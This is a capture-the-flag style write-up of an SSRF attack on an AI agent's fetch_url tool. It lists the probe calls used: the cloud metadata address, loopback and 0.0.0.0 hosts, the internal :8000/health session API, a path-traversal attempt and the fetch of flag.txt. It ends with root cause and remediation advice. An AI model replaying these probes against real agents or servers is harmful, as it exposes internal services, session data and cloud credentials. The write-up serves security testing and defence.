# Advanced L6 — The Enemy Within

| | |
|---|---|
| **Class** | SSRF — agent fetch tool reaches internal-only services |
| **CWE** | CWE-918 (Server-Side Request Forgery) |
| **OWASP LLM** | LLM06:2025 — Excessive Agency |
| **Severity** | High (assessed) |
| **Flag** | `flag-XXXXXX` (redacted) |

## The target

A persona exposing `fetch_url(url)` — "retrieves and summarizes content
from a given external URL." External-looking, but the fetch runs
server-side inside the session pod.

## Establishing the surface

Hostname and scheme probes mapped the reach:

```text
fetch_url('1+1')                          → Error evaluating expression
fetch_url('http://169.254.169.254/…')     → Error (metadata blocked)
fetch_url('ftp://…', 'gopher://…')        → Error (scheme allowlist)
fetch_url('https://localhost/…')          → SSL error (http only)
fetch_url('http://127.0.0.1/')            → "WELCOME TO THE INTERNAL WEBSITE!"
fetch_url('http://0.0.0.0/')              → same internal site
fetch_url('http://localhost/../../flag')  → same (path normalized)
fetch_url('http://localhost:8000/health') → live JSON:
    {"status":"healthy","session_id":"…",
     "completed_levels":[…],"max_level":9}
```

Loopback was fully reachable — including the platform's own session API.

## The path

```text
fetch_url('http://localhost/FLAG')      → internal site (case variants same)
fetch_url('http://localhost/flag/')     → internal site
fetch_url('http://localhost/flag.txt')  → flag-XXXXXX
```

The internal vhost served the flag at a guessable static path; every other
path returned the same landing page, which made `flag.txt` the one
interesting probe in a small sweep.

## Root cause

`fetch_url` had no egress policy: no loopback/private-IP filtering, no
scheme restriction beyond http(s), and no separation between "external
URL" and "the pod's own localhost." The tool was a confused deputy — the
model asked for a URL, the backend fetched *anything* reachable from
inside the perimeter, including the platform's own health/session API.

## Impact

Classic SSRF blast radius: internal service discovery (`:8000/health`
leaked session state), access to loopback-only applications, and a path
to cloud metadata where not blocked. In production this is the pivot from
"chat bot" to "internal network client."

## Remediation

1. Egress-allowlist `fetch_url`: deny loopback, RFC1918, link-local
   (169.254.0.0/16), and non-http(s) schemes at the HTTP client layer.
2. Resolve-then-pin DNS to defeat rebinding; don't trust the hostname
   string.
3. The session API should not be reachable from the same trust domain as
   untrusted fetch targets — network-segment the agent's egress.
